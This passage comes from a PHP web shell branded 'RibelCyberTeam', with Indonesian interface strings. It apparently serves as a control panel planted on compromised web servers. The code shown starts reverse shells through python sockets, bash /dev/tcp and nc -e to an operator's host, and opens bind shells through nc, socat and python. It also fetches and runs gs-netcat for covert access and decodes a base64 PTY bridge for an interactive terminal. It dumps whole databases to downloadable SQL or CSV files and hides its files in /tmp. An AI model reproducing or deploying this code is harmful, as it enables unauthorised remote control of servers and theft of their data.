                if (which_bin('python3')) { $c = "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$lh\",$lp));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])' 2>>" . escapeshellarg($sh_err); }
                elseif (which_bin('bash')) { $c = "bash -c 'bash -i >& /dev/tcp/$lh/$lp 0>&1' 2>>" . escapeshellarg($sh_err); }
                elseif ($nc) { $c = "$nc $lh $lp -e /bin/sh 2>>" . escapeshellarg($sh_err); }
            }
            $run = "setsid sh -c " . escapeshellarg($c . " >" . $sh_log . " 2>&1") . " >/dev/null 2>&1 & echo \$!";
            $e = F('ex'); @$e($run, $o);
            $pid = isset($o[0]) ? (int)trim($o[0]) : 0;
            if ($pid > 0) { @file_put_contents($sh_pid, $pid); $sh_msg = "Reverse shell ke $lh:$lp [$method] dijalankan. PID: $pid"; }
            else { $sh_msg = "Reverse shell [$method] dijalankan (PID tidak terdeteksi)."; }
        }
    }
    if ($sa === 'start_bind') {
        ensure_dir($sh_dir);
        $bp = isset($_POST['bport']) ? (int)$_POST['bport'] : 0;
        $method = isset($_POST['bmethod']) ? $_POST['bmethod'] : 'auto';
        if ($bp < 1 || $bp > 65535) { $sh_msg = 'Bind port tidak valid.'; }
        else {
            $nc = which_bin('nc') ? which_bin('nc') : which_bin('ncat');
            $c  = null;
            if ($method === 'ncat') { $nc2 = which_bin('ncat'); if (!$nc2) $sh_msg = 'ncat tidak ada.'; else $c = "$nc2 -lvnp $bp -e /bin/sh 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'nc') { if (!$nc) $sh_msg = 'nc tidak ada.'; else $c = "$nc -lvnp $bp -e /bin/sh 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'socat') { $sc = which_bin('socat'); if (!$sc) $sh_msg = 'socat tidak ada.'; else $c = "$sc TCP-LISTEN:$bp,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'python') { $py = which_bin('python3') ? which_bin('python3') : which_bin('python'); if (!$py) $sh_msg = 'python tidak ada.'; else { $code = "import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(('0.0.0.0',$bp));s.listen(1);c,a=s.accept();[os.dup2(c.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/bash')"; $c = "$py -c " . escapeshellarg($code) . " 2>>" . escapeshellarg($sh_err); } }
            else {
                if (!$nc) $sh_msg = 'nc / ncat tidak ada.';
                elseif (strpos($nc, 'ncat') !== false) $c = "$nc -lvnp $bp -e /bin/sh 2>>" . escapeshellarg($sh_err);
                else $c = "rm -f /tmp/.rct_b; mkfifo /tmp/.rct_b; cat /tmp/.rct_b | /bin/sh -i 2>&1 | $nc -lvnp $bp > /tmp/.rct_b";
            }
            if ($c) {
                $run = "setsid sh -c " . escapeshellarg($c . " >" . $sh_log . " 2>&1") . " >/dev/null 2>&1 & echo \$!";
                $e = F('ex'); @$e($run, $o);
                $pid = isset($o[0]) ? (int)trim($o[0]) : 0;
                if ($pid > 0) { @file_put_contents($sh_pid, $pid); $sh_msg = "Bind shell listening di port $bp [$method]. PID: $pid"; }
                else { $sh_msg = "Bind shell [$method] dijalankan."; }
            }
        }
    }
    if ($sa === 'stop_shell') {
        ensure_dir($sh_dir);
        $pid = @is_file($sh_pid) ? (int)@file_get_contents($sh_pid) : 0;
        kill_pid($pid); pkill_f('nc -e /bin/sh'); pkill_f('bash -i'); pkill_f('nc -lvnp'); pkill_f('socat TCP-LISTEN');
        @unlink($sh_pid); @unlink($sh_log); @unlink($sh_err); @rmdir($sh_dir);
        $sh_msg = 'Shell dihentikan.';
    }
    if ($sa === 'gs_download') {
        ensure_dir($gs_dir);
        if (gs_present()) $sh_msg = 'gs-netcat sudah ada.';
        elseif (gs_download_bin()) $sh_msg = 'gs-netcat diunduh.';
        else $sh_msg = 'Gagal unduh. Upload manual ke .rct_gsocket/gs-netcat.';
    }
    if ($sa === 'gs_start') {
        ensure_dir($gs_dir);
        if (!gs_present()) { $sh_msg = 'gs-netcat tidak ada. Klik Download dulu.'; } 
        else {
            $shell_path = ''; foreach (array('/bin/bash','/bin/sh','/bin/ash') as $c) { if (@is_executable($c)) { $shell_path = $c; break; } }
            if ($shell_path === '') { $sh_msg = 'Tidak ada shell di server.'; } 
            else {
                $secret = gs_get_secret(); $bin = gs_bin_path();
                $c = escapeshellarg($bin) . " -l -s " . escapeshellarg($secret) . " -i -e " . escapeshellarg($shell_path . ' -il');
                $run = "setsid sh -c " . escapeshellarg($c . " >" . $gs_log . " 2>&1") . " >/dev/null 2>&1 & echo \$!";
                $e = F('ex'); @$e($run, $o);
                $pid = isset($o[0]) ? (int)trim($o[0]) : 0;
                if ($pid > 0) { @file_put_contents($gs_pid, $pid); $sh_msg = "GSocket daemon jalan. PID: $pid\nSecret: $secret\nShell: $shell_path"; }
                else { $sh_msg = "GSocket dijalankan. Secret: $secret\nShell: $shell_path"; }
            }
        }
    }
    if ($sa === 'gs_stop') {
        ensure_dir($gs_dir);
        $pid = @is_file($gs_pid) ? (int)@file_get_contents($gs_pid) : 0;
        kill_pid($pid); pkill_f('gs-netcat'); @unlink($gs_pid); @unlink($gs_log); @rmdir($gs_dir);
        $sh_msg = 'GSocket daemon dihentikan.';
    }
    if ($sa === 'gs_rotate') {
        ensure_dir($gs_dir); @unlink($gs_secret); $new = gs_get_secret();
        $sh_msg = "Secret baru: $new\nRestart daemon agar berlaku.";
    }
}

if (isset($_GET['shell_poll'])) {
    header('Content-Type: text/plain; charset=utf-8');
    $o = @is_file($sh_log) ? @file_get_contents($sh_log) : '';
    $e = @is_file($sh_err) ? @file_get_contents($sh_err) : '';
    $p = @is_file($sh_pid) ? (int)@file_get_contents($sh_pid) : 0;
    echo "[pid] " . ($p ? $p : 'none') . "\n";
    echo "[alive] " . (pid_alive($p) ? 'yes' : 'no') . "\n";
    echo "--- stdout ---\n" . ($o ? $o : '(empty)') . "\n";
    echo "--- stderr ---\n" . ($e ? $e : '(empty)') . "\n";
    exit;
}
if (isset($_GET['gs_poll'])) {
    header('Content-Type: text/plain; charset=utf-8');
    $p = @is_file($gs_pid) ? (int)@file_get_contents($gs_pid) : 0;
    $s = @is_file($gs_secret) ? trim(@file_get_contents($gs_secret)) : '(belum dibuat)';
    $l = @is_file($gs_log) ? @file_get_contents($gs_log) : '(kosong)';
    $cmd = ($s !== '(belum dibuat)' && $s !== '') ? "gs-netcat -s $s -i" : '(no secret)';
    echo "[pid] " . ($p ? $p : 'none') . "\n";
    echo "[alive] " . (pid_alive($p) ? 'yes' : 'no') . "\n";
    echo "[arch] " . (gs_arch() ? gs_arch() : 'unknown') . "\n";
    echo "[binary] " . (gs_present() ? 'present' : 'missing') . "\n";
    echo "[secret] $s\n";
    echo "[command] $cmd\n";
    echo "--- log ---\n$l\n";
    exit;
}
if (isset($_GET['stats'])) {
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    $u = @file_get_contents('/proc/uptime'); $up = 0; if ($u) { $a = explode(' ', $u); $up = (int)$a[0]; }
    $m = @file_get_contents('/proc/meminfo'); $mt = $ma = 0;
    if ($m) {
        if (preg_match('/MemTotal:\s+(\d+)/', $m, $x)) $mt = (int)$x[1];
        if (preg_match('/MemAvailable:\s+(\d+)/', $m, $x)) $ma = (int)$x[1];
    }
    $df = @disk_free_space(dirname(__FILE__)); $dt = @disk_total_space(dirname(__FILE__));
    $load = @file_get_contents('/proc/loadavg'); $load = $load ? trim($load) : '-';
    echo json_encode(array('uptime' => $up, 'uptime_h' => $up ? floor($up/3600).'h '.floor(($up%3600)/60).'m '.($up%60).'s' : '-', 'mem_total' => $mt, 'mem_avail' => $ma, 'mem_pct' => $mt > 0 ? round(($mt - $ma) / $mt * 100, 1) : 0, 'mem_used' => $mt > 0 ? ($mt - $ma) : 0, 'disk_free' => $df, 'disk_total' => $dt, 'disk_pct' => ($dt > 0 && $df !== false) ? round(($dt - $df) / $dt * 100, 1) : 0, 'load' => $load, 'ts' => time()));
    exit;
}
$pt_dir = '/tmp/.rct_putty_' . substr(md5(__FILE__), 0, 8);
if (!@is_dir($pt_dir)) @mkdir($pt_dir, 0700, true);
if (!@is_dir($pt_dir) || !@is_writable($pt_dir)) $pt_dir = dirname(__FILE__) . '/.rct_putty';
function putty_live_pid() {
    global $pt_dir;
    $a = @is_file($pt_dir . '/alive') ? (int)trim(@file_get_contents($pt_dir . '/alive')) : 0;
    if ($a > 0 && pid_alive($a)) return $a;
    $p = @is_file($pt_dir . '/pid.txt') ? (int)trim(@file_get_contents($pt_dir . '/pid.txt')) : 0;
    if ($p > 0 && pid_alive($p)) return $p;
    return 0;
}
function putty_kill($pid) {
    if ($pid <= 0) return;
    $f = F('ex'); @$f('kill -TERM -' . (int)$pid . ' 2>/dev/null; sleep 0.2; kill -9 -' . (int)$pid . ' 2>/dev/null');
    kill_pid($pid);
}
function putty_launch($inner, $cwd, $outfile) {
    $e = F('ex'); $o = array();
    $line = 'cd ' . escapeshellarg($cwd) . ' 2>/dev/null || cd /; ' . $inner . ' >' . escapeshellarg($outfile) . ' 2>&1';
    $run = 'setsid sh -c ' . escapeshellarg($line) . ' >/dev/null 2>&1 & echo $!';
    @$e($run, $o);
    return isset($o[0]) ? (int)trim($o[0]) : 0;
}
function putty_read_chunk($file, $off) {
    clearstatcache();
    $size = @is_file($file) ? @filesize($file) : 0;
    if ($size === false) $size = 0;
    $data = '';
    if ($size > $off) {
        $fh = @fopen($file, 'rb');
        if ($fh) {
            @fseek($fh, $off);
            $data = @fread($fh, min(262144, $size - $off));
            @fclose($fh);
            if ($data === false) $data = '';
        }
    }
    $noff = $off + strlen($data);
    return array($data, $noff, $size);
}
if (isset($_GET['putty'])) {
    $pa = (string)$_GET['putty'];
    ensure_dir($pt_dir);
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    $pout = array('ok' => true);
    if ($pa === 'start') {
        $pcwd = isset($_POST['cwd']) ? (string)$_POST['cwd'] : $cwd_real;
        if ($pcwd === '' || !@is_dir($pcwd)) $pcwd = $cwd_real;
        $old = putty_live_pid();
        if ($old > 0) putty_kill($old);
        foreach (array('alive', 'pid.txt') as $pf) {
            $v = @is_file($pt_dir . '/' . $pf) ? (int)trim(@file_get_contents($pt_dir . '/' . $pf)) : 0;
            if ($v > 0 && $v !== $old) putty_kill($v);
        }
        $legacy = dirname(__FILE__) . '/.rct_putty';
        if ($pt_dir !== $legacy && @is_dir($legacy)) {
            foreach (array('alive', 'pid.txt') as $lf) {
                $lv = @is_file($legacy . '/' . $lf) ? (int)trim(@file_get_contents($legacy . '/' . $lf)) : 0;
                if ($lv > 0) putty_kill($lv);
            }
            foreach (array('cmd','out','alive','pid.txt','mode.txt','cwd.txt','cmdpipe','bridge.log','rcfile','pty_bridge.py','job.sh','job.out','job.rc','job.pid','job.cwd') as $lf) @unlink($legacy . '/' . $lf);
            @rmdir($legacy);
        }
        @file_put_contents($pt_dir . '/cmd', '');
        @file_put_contents($pt_dir . '/out', '');
        @unlink($pt_dir . '/alive');
        @unlink($pt_dir . '/cmdpipe');
        @unlink($pt_dir . '/bridge.log');
        $rcf_ok = (@file_put_contents($pt_dir . '/rcfile', "[ -f \"\$HOME/.bashrc\" ] && . \"\$HOME/.bashrc\"\nexport PS1='\\w \\$ '\n") !== false);
        $py = '';
        $e0 = F('ex'); $o0 = array(); $rc0 = 1;
        @$e0('for p in /usr/bin/python3 /usr/local/bin/python3 /bin/python3 /opt/python3/bin/python3 /usr/local/bin/python3.11 /usr/local/bin/python3.9; do [ -x "$p" ] && { echo "$p"; break; }; done; command -v python3 2>/dev/null', $o0, $rc0);
        if (isset($o0[0]) && trim($o0[0]) !== '') $py = trim($o0[0]);
        if ($py === '') { $py = which_bin('python3'); }
        if ($py === '') {
            foreach (array('/usr/bin/python3','/usr/local/bin/python3','/bin/python3','/opt/python3/bin/python3') as $pc) {
                if (@is_executable($pc)) { $py = $pc; break; }
            }
        }
        $br = $pt_dir . '/pty_bridge.py';
        $src = base64_decode('IyEvdXNyL2Jpbi9lbnYgcHl0aG9uMwppbXBvcnQgb3MsIHB0eSwgc2VsZWN0LCBzeXMsIGZjbnRsLCB0ZXJtaW9zLCBzdHJ1Y3QsIHRyYWNlYmFjawoKc3RhdGVfZGlyID0gc3lzLmFyZ3ZbMV0KY3dkID0gc3lzLmFyZ3ZbMl0gaWYgbGVuKHN5cy5hcmd2KSA+IDIgZWxzZSBOb25lCm9zLm1ha2VkaXJzKHN0YXRlX2RpciwgZXhpc3Rfb2s9VHJ1ZSkKY21kX2YsIG91dF9mLCBhbGl2ZV9mID0gKG9zLnBhdGguam9pbihzdGF0ZV9kaXIsIG4pIGZvciBuIGluICgiY21kIiwgIm91dCIsICJhbGl2ZSIpKQpyY19mID0gb3MucGF0aC5qb2luKHN0YXRlX2RpciwgInJjZmlsZSIpCm9wZW4oYWxpdmVfZiwgInciKS53cml0ZShzdHIob3MuZ2V0cGlkKCkpKQoKcGlkLCBmZCA9IHB0eS5mb3JrKCkKaWYgcGlkID09IDA6CiAgICBvcy5lbnZpcm9uWyJURVJNIl0gPSAieHRlcm0tMjU2Y29sb3IiCiAgICBvcy5lbnZpcm9uWyJMQU5HIl0gPSAiQy5VVEYtOCIKICAgIGlmIGN3ZCBhbmQgb3MucGF0aC5pc2Rpcihjd2QpOgogICAgICAgIHRyeToKICAgICAgICAgICAgb3MuY2hkaXIoY3dkKQogICAgICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgICAgICBwYXNzCiAgICBhcmdzID0gWyIvYmluL2Jhc2giLCAiLWkiXQogICAgaWYgb3MucGF0aC5pc2ZpbGUocmNfZik6CiAgICAgICAgYXJncyA9IFsiL2Jpbi9iYXNoIiwgIi0tcmNmaWxlIiwgcmNfZiwgIi1pIl0KICAgIG9zLmV4ZWN2KCIvYmluL2Jhc2giLCBhcmdzKQoKdHJ5OgogICAgZmNudGwuaW9jdGwoZmQsIHRlcm1pb3MuVElPQ1NXSU5TWiwgc3RydWN0LnBhY2soIkhISEgiLCA1MCwgMjAwLCAwLCAwKSkKZXhjZXB0IE9TRXJyb3I6CiAgICBwYXNzCgpzZW50ID0gMAp0cnk6CiAgICB3aGlsZSBUcnVlOgogICAgICAgIHRyeToKICAgICAgICAgICAgZGF0YSA9IG9wZW4oY21kX2YsICJyYiIpLnJlYWQoKQogICAgICAgICAgICBpZiBsZW4oZGF0YSkgPiBzZW50OgogICAgICAgICAgICAgICAgb3Mud3JpdGUoZmQsIGRhdGFbc2VudDpdKQogICAgICAgICAgICAgICAgc2VudCA9IGxlbihkYXRhKQogICAgICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgICAgICBwYXNzCiAgICAgICAgciwgXywgXyA9IHNlbGVjdC5zZWxlY3QoW2ZkXSwgW10sIFtdLCAwLjA4KQogICAgICAgIGlmIGZkIGluIHI6CiAgICAgICAgICAgIHRyeToKICAgICAgICAgICAgICAgIGNodW5rID0gb3MucmVhZChmZCwgNjU1MzYpCiAgICAgICAgICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgICAgICAgICAgYnJlYWsKICAgICAgICAgICAgaWYgbm90IGNodW5rOgogICAgICAgICAgICAgICAgYnJlYWsKICAgICAgICAgICAgd2l0aCBvcGVuKG91dF9mLCAiYWIiKSBhcyBmOgogICAgICAgICAgICAgICAgZi53cml0ZShjaHVuaykKICAgICAgICAgICAgICAgIGYuZmx1c2goKQpleGNlcHQgRXhjZXB0aW9uOgogICAgdHJ5OgogICAgICAgIHdpdGggb3BlbihvdXRfZiwgImFiIikgYXMgZjoKICAgICAgICAgICAgZi53cml0ZShiIlxyXG5bYnJpZGdlXSAiICsgdHJhY2ViYWNrLmZvcm1hdF9leGMoKS5yZXBsYWNlKCJcbiIsICJcclxuIikuZW5jb2RlKCJ1dGYtOCIsICJyZXBsYWNlIikpCiAgICBleGNlcHQgT1NFcnJvcjoKICAgICAgICBwYXNzCmZpbmFsbHk6CiAgICB0cnk6CiAgICAgICAgb3MudW5saW5rKGFsaXZlX2YpCiAgICBleGNlcHQgT1NFcnJvcjoKICAgICAgICBwYXNzCg==');
        $br_ok = ($src !== false && $src !== '' && @file_put_contents($br, $src) !== false);
        if ($br_ok) @chmod($br, 0755);
        $pid = 0; $mode = '';
        if ($py && $br_ok) {
            $pid = putty_launch('nohup ' . escapeshellarg($py) . ' ' . escapeshellarg($br) . ' ' . escapeshellarg($pt_dir) . ' ' . escapeshellarg($pcwd), $pcwd, $pt_dir . '/bridge.log');
            $mode = 'pty';
        } else {
            $f = F('ex'); @$f('mkfifo ' . escapeshellarg($pt_dir . '/cmdpipe') . ' 2>/dev/null');
            $sh = '';
            $o1 = array(); $rc1 = 1;
            @$f('for p in /bin/bash /usr/bin/bash /usr/local/bin/bash; do [ -x "$p" ] && { echo "$p"; break; }; done; command -v bash 2>/dev/null', $o1, $rc1);
            if (isset($o1[0]) && trim($o1[0]) !== '') $sh = trim($o1[0]);
            if ($sh === '') { $sh = which_bin('bash'); }
            if (!$sh) {
                foreach (array('/bin/bash','/usr/bin/bash','/usr/local/bin/bash') as $sb) {
                    if (@is_executable($sb)) { $sh = $sb; break; }
                }
            }
            if (!$sh) $sh = which_bin('sh'); if (!$sh) $sh = '/bin/sh';
            $rcf = $pt_dir . '/rcfile';
            $bit = '';
            if (strpos(basename($sh), 'bash') !== false && $rcf !== '' && $rcf_ok) {
                $bit = '--rcfile ' . escapeshellarg($rcf) . ' ';
            }
            $pidf = $pt_dir . '/pid.txt';
            @file_put_contents($pidf, '');
            $sbin = '';
            $o2 = array(); $rc2 = 1;
            @$f('for p in /usr/bin/script /bin/script /usr/local/bin/script; do [ -x "$p" ] && { echo "$p"; break; }; done; command -v script 2>/dev/null', $o2, $rc2);
            if (isset($o2[0]) && trim($o2[0]) !== '') $sbin = trim($o2[0]);
            if ($sbin !== '' && strpos(basename($sh), 'bash') !== false) {
                $cmdstr = escapeshellarg($sh) . ' ' . $bit . '-i';
                $inner = 'export TERM=xterm-256color; echo $$ > ' . escapeshellarg($pidf) . '; exec 3<>' . escapeshellarg($pt_dir . '/cmdpipe') . '; exec ' . escapeshellarg($sbin) . ' -qfc ' . escapeshellarg($cmdstr) . ' /dev/null <' . escapeshellarg($pt_dir . '/cmdpipe');
                $pid = putty_launch($inner, $pcwd, $pt_dir . '/out');
                $mode = 'script';
            } else {
                $inner = 'export TERM=xterm-256color; echo $$ > ' . escapeshellarg($pidf) . '; exec 3<>' . escapeshellarg($pt_dir . '/cmdpipe') . '; exec ' . escapeshellarg($sh) . ' ' . $bit . '-i <' . escapeshellarg($pt_dir . '/cmdpipe');
                $pid = putty_launch($inner, $pcwd, $pt_dir . '/out');
                $mode = 'fifo';
            }
            usleep(150000);
            $sp = (int)trim((string)@file_get_contents($pidf));
            if ($sp > 0) $pid = $sp;
        }
        if ($mode !== 'fifo' && $mode !== 'script') @file_put_contents($pt_dir . '/pid.txt', $pid);
        @file_put_contents($pt_dir . '/mode.txt', $mode);
        @file_put_contents($pt_dir . '/cwd.txt', $pcwd);
        $epid = $pid > 0 ? $pid : putty_live_pid();
        $pout = array('ok' => $pid > 0, 'pid' => $epid, 'mode' => $mode, 'python' => $py ? $py : '', 'alive' => pid_alive($pid) || putty_live_pid() > 0, 'cwd' => $pcwd);
    } elseif ($pa === 'send') {
        $data = isset($_POST['data']) ? (string)$_POST['data'] : '';
        $mode = trim((string)@file_get_contents($pt_dir . '/mode.txt'));
        if ($data !== '') {
            if ($mode === 'fifo' || $mode === 'script') { $data = str_replace("\r", "\n", $data); @file_put_contents($pt_dir . '/cmdpipe', $data); }
            else @file_put_contents($pt_dir . '/cmd', $data, FILE_APPEND | LOCK_EX);
        }
        $pout = array('ok' => $data !== '' && $mode !== '', 'alive' => putty_live_pid() > 0);
    } elseif ($pa === 'poll') {
        $off = isset($_POST['off']) ? (int)$_POST['off'] : (isset($_GET['off']) ? (int)$_GET['off'] : 0);
        if ($off < 0) $off = 0;
        $r = putty_read_chunk($pt_dir . '/out', $off);
        $pid = putty_live_pid();
        $pout = array('ok' => true, 'data_b64' => base64_encode($r[0]), 'off' => $r[1], 'size' => $r[2], 'more' => $r[2] > $r[1], 'alive' => $pid > 0, 'pid' => $pid, 'mode' => trim((string)@file_get_contents($pt_dir . '/mode.txt')));
    } elseif ($pa === 'stop') {
        $mode = trim((string)@file_get_contents($pt_dir . '/mode.txt'));
        if ($mode === 'pty') @file_put_contents($pt_dir . '/cmd', "\x03exit\r", FILE_APPEND | LOCK_EX);
        $pids = array();
        foreach (array('pid.txt', 'alive') as $pf) {
            $v = @is_file($pt_dir . '/' . $pf) ? (int)trim(@file_get_contents($pt_dir . '/' . $pf)) : 0;
            if ($v > 0) $pids[] = $v;
        }
        $lp = putty_live_pid(); if ($lp > 0) $pids[] = $lp;
        $pids = array_unique($pids);
        foreach ($pids as $kp) putty_kill($kp);
        @unlink($pt_dir . '/pid.txt'); @unlink($pt_dir . '/alive');
        $pout = array('ok' => true, 'alive' => false);
    } elseif ($pa === 'status') {
        $pid = putty_live_pid();
        $pout = array('ok' => true, 'alive' => $pid > 0, 'pid' => $pid, 'mode' => trim((string)@file_get_contents($pt_dir . '/mode.txt')), 'cwd' => trim((string)@file_get_contents($pt_dir . '/cwd.txt')),
            'debug' => array('dir' => $pt_dir, 'pid_txt' => trim((string)@file_get_contents($pt_dir . '/pid.txt')), 'alive_txt' => trim((string)@file_get_contents($pt_dir . '/alive')), 'posix' => function_exists('posix_kill') ? 1 : 0, 'proc' => @is_dir('/proc') ? 1 : 0));
    }
    echo json_encode($pout);
    exit;
}
if (isset($_POST['action']) && $_POST['action'] === 'dbcli_dump') {
    $cfg = (isset($_SESSION['dbcli_cfg']) && is_array($_SESSION['dbcli_cfg'])) ? $_SESSION['dbcli_cfg'] : null;
    if ($cfg) {
        $dconn = dbcli_connect($cfg);
        if ($dconn['ok']) {
            $tbl = isset($_POST['dbtbl']) ? (string)$_POST['dbtbl'] : '';
            $tl = dbcli_tables($dconn);
            $tables = array();
            if ($tbl === '__ALL__' && $tl['ok']) $tables = $tl['list'];
            elseif ($tbl !== '' && $tl['ok'] && in_array($tbl, $tl['list'], true)) $tables = array($tbl);
            if ($tables) {
                $label = ($cfg['driver'] === 'sqlite') ? basename((string)$cfg['path']) : (string)$cfg['dbname'];
                $sql = "-- DB Client dump\n-- driver: " . $dconn['driver'] . "\n-- db: " . $label . "\n-- time: " . date('c') . "\n";
                foreach ($tables as $t) $sql .= dbcli_dump_table_sql($dconn, $t);
                $fn = preg_replace('/[^A-Za-z0-9_.-]/', '_', $label) . '_' . ($tbl === '__ALL__' ? 'all' : preg_replace('/[^A-Za-z0-9_.-]/', '_', $tbl)) . '.sql';
                header('Content-Type: application/sql; charset=utf-8');
                header('Content-Disposition: attachment; filename="' . $fn . '"');
                header('Content-Length: ' . strlen($sql));
                echo $sql; exit;
            }
        }
    }
    header('Content-Type: text/plain; charset=utf-8');
    echo "Dump gagal: tidak ada koneksi aktif atau tabel tidak valid."; exit;
}
if (isset($_POST['action']) && $_POST['action'] === 'dbcli_csv') {
    $cfg = (isset($_SESSION['dbcli_cfg']) && is_array($_SESSION['dbcli_cfg'])) ? $_SESSION['dbcli_cfg'] : null;
    if ($cfg) {
        $dconn = dbcli_connect($cfg);
        if ($dconn['ok']) {
            $tbl = isset($_POST['dbtbl']) ? (string)$_POST['dbtbl'] : '';
            $tl = dbcli_tables($dconn);
            if ($tbl !== '' && $tl['ok'] && in_array($tbl, $tl['list'], true)) {
                $rr = wpsx_db_select($dconn, 'SELECT * FROM ' . dbcli_qident($dconn['driver'], $tbl));
                if ($rr['ok']) {
                    $cols = array();
                    if (!empty($rr['rows'])) $cols = array_keys($rr['rows'][0]);
                    else { $cl = dbcli_columns($dconn, $tbl); if ($cl['ok']) { foreach ($cl['cols'] as $c) $cols[] = $c['name']; } }
                    $fh = fopen('php://temp', 'w+');
                    if ($cols) fputcsv($fh, $cols);
                    foreach ($rr['rows'] as $row) {
                        $line = array();
                        foreach ($cols as $c) $line[] = (isset($row[$c]) && $row[$c] !== null) ? (string)$row[$c] : '';
                        fputcsv($fh, $line);
                    }
                    rewind($fh); $csv = stream_get_contents($fh); fclose($fh);
                    $label = ($cfg['driver'] === 'sqlite') ? basename((string)$cfg['path']) : (string)$cfg['dbname'];
                    $fn = preg_replace('/[^A-Za-z0-9_.-]/', '_', $label) . '_' . preg_replace('/[^A-Za-z0-9_.-]/', '_', $tbl) . '.csv';
                    header('Content-Type: text/csv; charset=utf-8');
                    header('Content-Disposition: attachment; filename="' . $fn . '"');
                    header('Content-Length: ' . (strlen($csv) + 3));
                    echo "\xEF\xBB\xBF" . $csv; exit;
                }
            }
        }
    }
    header('Content-Type: text/plain; charset=utf-8');
    echo "CSV gagal: tidak ada koneksi aktif atau tabel tidak valid."; exit;
}
if (isset($_POST['cred_dbopen'])) {
    $drv = isset($_POST['cdb_driver']) ? (string)$_POST['cdb_driver'] : 'mysql';
    if (!in_array($drv, array('mysql', 'pgsql', 'sqlite'), true)) $drv = 'mysql';
    $_SESSION['dbcli_cfg'] = array(
        'driver' => $drv,
        'host' => isset($_POST['cdb_host']) ? trim((string)$_POST['cdb_host']) : 'localhost',
        'port' => isset($_POST['cdb_port']) ? (int)$_POST['cdb_port'] : 0,
        'user' => isset($_POST['cdb_user']) ? (string)$_POST['cdb_user'] : '',
        'pass' => isset($_POST['cdb_pass']) ? (string)$_POST['cdb_pass'] : '',
        'dbname' => isset($_POST['cdb_db']) ? trim((string)$_POST['cdb_db']) : '',
        'path' => isset($_POST['cdb_path']) ? trim((string)$_POST['cdb_path']) : '',
    );
    $bp = isset($_POST['cred_path']) ? (string)$_POST['cred_path'] : '';
    header('Location: ?tab=dbcli&path=' . urlencode($bp), true, 302);
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=utf-8">
<title>root@RibelCyberTeam:~#</title>
<link rel="icon" href="https://cdn.shellbypass.com/images/img1.jpg" type="image/png">
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/lenis@1.1.14/dist/lenis.css">
<style type="text/css">
body{margin:0;padding:0;background:#0f1117;color:#d6d6d6;font-family:Tahoma,Arial,sans-serif;font-size:12px;}
.top{background:#151922;border-bottom:1px solid #2a3140;padding:14px;}
.title{font-size:18px;color:#fff;font-weight:bold;}
.muted{color:#8e99ab;}
.path{color:#7ee787;font-weight:bold;}
.wrap{padding:14px;}
.fm-table {
    table-layout: auto;
    width: 100%;
}
.fm-table th, .fm-table td {
    white-space: nowrap;
}
.fm-table .col-check {
    width: 1%;
    text-align: center;
}
.fm-table .col-small {
    width: 1%;
}
.fm-table .col-med {
    width: 1%;
}
.fm-table .col-actions {
    width: 1%;
}
.fm-table .col-actions {
    text-align: right;
}
.fm-table td.quick {
    text-align: right;
    white-space: nowrap;
}
.fm-table .col-name {
    width: auto;
    white-space: normal;
    word-break: break-all;
    min-width: 150px;
}
.box{background:#151922;border:1px solid #2a3140;padding:12px;margin-bottom:12px;border-radius:8px;}
.mail-form{padding:16px;}
.mail-form .name{font-size:14px;}
.mf-sub{color:#8e99ab;font-size:11px;margin:2px 0 14px 0;}
.mf-row{margin-bottom:12px;}
.mf-cols{display:flex;gap:12px;flex-wrap:wrap;margin-bottom:12px;}
.mf-col{flex:1;min-width:220px;}
.mf-label{display:block;color:#9fb0c7;font-size:11px;letter-spacing:.03em;text-transform:uppercase;margin-bottom:5px;}
.mail-form input[type=text]{padding:9px;}
.mail-form textarea{height:auto;padding:9px;line-height:1.5;resize:vertical;}
.mf-foot{display:flex;gap:10px;align-items:center;flex-wrap:wrap;border-top:1px solid #232b39;padding-top:12px;margin-top:4px;}
.mf-foot .btn{padding:8px 18px;font-size:12px;}
.mail-result{width:auto;border-collapse:collapse;font-size:11px;margin-top:4px;}
.mail-result td{border:none;border-bottom:1px solid #1e2735;padding:4px 10px 4px 0;}
.mail-result td.mk{color:#8e99ab;white-space:nowrap;padding-right:16px;}
.mail-warn{margin-top:10px;padding:8px 10px;background:#2a2415;border:1px solid #5c4d22;border-radius:6px;color:#e3b341;font-size:11px;}
.mail-log{background:#0f1117;border:1px solid #232b39;border-radius:6px;padding:10px;margin-top:10px;max-height:200px;overflow:auto;font-size:11px;white-space:pre-wrap;word-break:break-all;}
.path a{color:#7ee787;text-decoration:none;}
.path a:hover{text-decoration:underline;}
.quick a, .quick form{display:inline;}
.quick .btn{padding:2px 6px;font-size:10px;}
.perm-green{color:#7ee787;font-weight:bold;}
.perm-white{color:#c9d1d9;font-weight:bold;}
.msg{background:#1b2330;border:1px solid #3b4a63;color:#9ed0ff;padding:10px;margin-bottom:12px;border-radius:8px;}
input[type=text], input[type=password], input[type=email], input[type=number], input[type=url], input[type=search], textarea, input[type=file]{width:100%;box-sizing:border-box;background:#0f1117;color:#e6edf3;border:1px solid #30363d;padding:7px 9px;border-radius:6px;font-size:12px;outline:none;transition:border-color .15s, box-shadow .15s;}
input[type=text]:focus, input[type=password]:focus, input[type=email]:focus, input[type=number]:focus, input[type=url]:focus, input[type=search]:focus, textarea:focus, select:focus{border-color:#388bfd;box-shadow:0 0 0 2px rgba(56,139,253,0.18);}
input[type=text]::placeholder, input[type=password]::placeholder, textarea::placeholder{color:#5c6878;}
